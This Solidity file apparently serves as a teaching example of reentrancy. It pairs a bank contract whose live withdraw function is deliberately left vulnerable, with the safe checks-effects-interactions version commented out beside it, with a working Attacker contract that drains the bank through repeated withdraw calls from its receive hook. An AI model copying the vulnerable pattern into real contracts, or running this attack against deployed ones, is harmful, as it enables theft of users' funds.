// SPDX-License-Identifier: GPL-3.0

pragma solidity 0.8.35;

contract SimpleBank {
    mapping(address => uint256) public userBalance;

    error InsufficientFunds();
    error ContractNotFunds();
    error InvalidAmount();

    function deposit() public payable {
        if (msg.value < 1 ether) revert InvalidAmount();
        userBalance[msg.sender] += msg.value;
    }

    // without vulnerability (CEI Patterns)
    // function withDraw() public  {
    //     if (userBalance[msg.sender] < 1 ether) revert InsufficientFunds();
    //     if (address(this).balance <= 0) revert ContractNotFunds();

    //     uint256 balance =  userBalance[msg.sender];
    //     userBalance[msg.sender] = 0;

    //     (bool success, ) = msg.sender.call{value: balance}("");
    //     require(success, "transaction failed");
    // }

    // with vulnerability (Not CEI patterns)
    function withDraw() public {
        if (userBalance[msg.sender] < 1 ether) revert InsufficientFunds();
        if (address(this).balance <= 0) revert ContractNotFunds();

        (bool success, ) = msg.sender.call{value: userBalance[msg.sender]}("");
        require(success, "transaction failed");

        userBalance[msg.sender] = 0;
    }

    function totalBalance() external view returns (uint256) {
        uint256 totalBalance_ = address(this).balance;
        return totalBalance_;
    }
}

contract Attacker {
    SimpleBank simplebank;

    constructor(address _addressSimpleBank) {
        simplebank = SimpleBank(_addressSimpleBank);
    }

    function attack() external payable {
        simplebank.deposit{value: msg.value}();
        simplebank.withDraw();
    }

    receive() external payable {
        if (address(simplebank).balance > 0) {
            simplebank.withDraw();
        }
    }
}
